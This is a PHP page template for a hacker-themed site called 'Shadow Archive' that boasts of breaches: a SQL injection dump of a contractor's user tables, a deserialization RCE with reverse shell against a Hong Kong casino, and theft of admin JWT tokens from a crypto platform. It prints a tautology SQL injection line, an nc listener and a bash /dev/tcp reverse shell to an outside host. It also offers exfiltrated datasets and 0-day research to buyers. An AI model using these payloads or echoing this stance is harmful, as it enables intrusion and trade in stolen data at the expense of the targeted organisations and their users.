<?php 
    $title = "Shadow Archive | Active Intel";
    include('header.php'); 
?>

<main class="container py-5">
    <div class="row mb-5 animate__animated animate__pulse animate__infinite" style="animation-duration: 5s;">
        <div class="col-lg-12 text-center">
            <h1 class="viking-font display-4 text-white" style="text-shadow: 0 0 20px var(--blood-red);">SHADOW ARCHIVE</h1>
            <p class="hacker-font text-danger">>> WARNING: ACCESSING NON-DISCLOSED INTELLIGENCE SECTOR // CLEARANCE REQUIRED</p>
        </div>
    </div>

    <div class="row g-4">
        <div class="col-12 mb-4">
            <div class="p-3 border border-danger bg-black d-flex justify-content-between align-items-center">
                <span class="hacker-font text-danger small"><i class="fa-solid fa-database me-2"></i> TOTAL_DATA_EXFILTRATED: <span class="text-white">4.2 TB</span></span>
                <span class="hacker-font text-danger small"><i class="fa-solid fa-server me-2"></i> ACTIVE_SHELLS: <span class="text-white">14</span></span>
                <span class="hacker-font text-danger small"><i class="fa-solid fa-biohazard me-2"></i> RCE_DEPLOYMENTS: <span class="text-white">09</span></span>
            </div>
        </div>

        <div class="col-lg-12">
            <div class="viking-card p-4 mb-4 border-start border-danger border-5">
                <div class="row">
                    <div class="col-md-8">
                        <h4 class="hacker-font text-white mb-0">Project: [REDACTED] CONTRACTOR GRP</h4>
                        <p class="text-danger small mb-3">VECTOR: SQL INJECTION (UNION-BASED) // DATABASE DUMP</p>
                        <p class="text-secondary small">
                            Successfully exploited a vulnerable reporting endpoint to bypass authentication. 
                            Performed a full schema dump of the `users_master` and `contract_details` tables.
                        </p>
                        <div class="mt-3">
                            <code class="text-success bg-black p-2 border border-secondary d-block">
                                SELECT * FROM tbl_admin WHERE '1'='1' -- [SUCCESS] <br>
                                >> 142,000 ROWS EXTRACTED // .SQL ARCHIVED
                            </code>
                        </div>
                    </div>
                    <div class="col-md-4 text-end">
                        <div class="p-3 bg-dark border border-danger rounded-0">
                            <span class="hacker-font text-white small">INTEGRITY_COMPROMISE</span><br>
                            <span class="display-6 text-danger fw-bold">100%</span>
                        </div>
                    </div>
                </div>
            </div>
        </div>

        <div class="col-lg-12">
            <div class="viking-card p-4 mb-4 border-start border-warning border-5">
                <div class="row">
                    <div class="col-md-8">
                        <h4 class="hacker-font text-white mb-0">Project: NEON_CASINO_HONGKONG</h4>
                        <p class="text-warning small mb-3">VECTOR: REMOTE CODE EXECUTION (RCE) // SHELL_ACCESS</p>
                        <p class="text-secondary small">
                            Utilized a deserialization flaw in the backend Node.js processor to achieve a reverse shell. 
                            Established persistence and mapped internal network architecture.
                        </p>
                        <div class="mt-3">
                            <code class="text-warning bg-black p-2 border border-secondary d-block">
                                nc -lvnp 4444 [LISTENING...] <br>
                                bash -i >& /dev/tcp/vargr.valhalla/4444 0>&1 [CONNECTED]
                            </code>
                        </div>
                    </div>
                    <div class="col-md-4 text-end">
                        <div class="p-3 bg-dark border border-warning rounded-0">
                            <span class="hacker-font text-white small">NETWORK_PENETRATION</span><br>
                            <span class="display-6 text-warning fw-bold">ROOT</span>
                        </div>
                    </div>
                </div>
            </div>
        </div>

        <div class="col-lg-12">
            <div class="viking-card p-4 border-start border-info border-5">
                <div class="row">
                    <div class="col-md-8">
                        <h4 class="hacker-font text-white mb-0">Project: BIT-BRIDGE LIQUIDITY</h4>
                        <p class="text-info small mb-3">VECTOR: API EXPLOITATION // TOKEN_EXFIL</p>
                        <p class="text-secondary small">
                            Identified improper rate limiting and flawed JWT verification. 
                            Intercepted and exfiltrated administrative session tokens.
                        </p>
                    </div>
                    <div class="col-md-4 text-end">
                        <div class="p-3 bg-dark border border-info rounded-0">
                            <span class="hacker-font text-white small">ACCESS_LEVEL</span><br>
                            <span class="display-6 text-info fw-bold">ADMIN</span>
                        </div>
                    </div>
                </div>
            </div>
        </div>

        <div class="col-12 mt-5 text-center">
            <div class="p-4 border border-danger">
                <h3 class="viking-font text-white">WANT TO SEE THE FULL ARCHIVE?</h3>
                <p class="hacker-font text-danger">Proprietary 0-day research and exfiltrated datasets are available only to high-tier investors and defense partners.</p>
                <a href="/"><button class="btn-valhalla mt-3" onclick="Valhalla.loadModule('contact', 'terminal-welcome')">ESTABLISH CLEARANCE</button></a>
            </div>
        </div>
    </div>
</main>

<?php include('footer.php'); ?>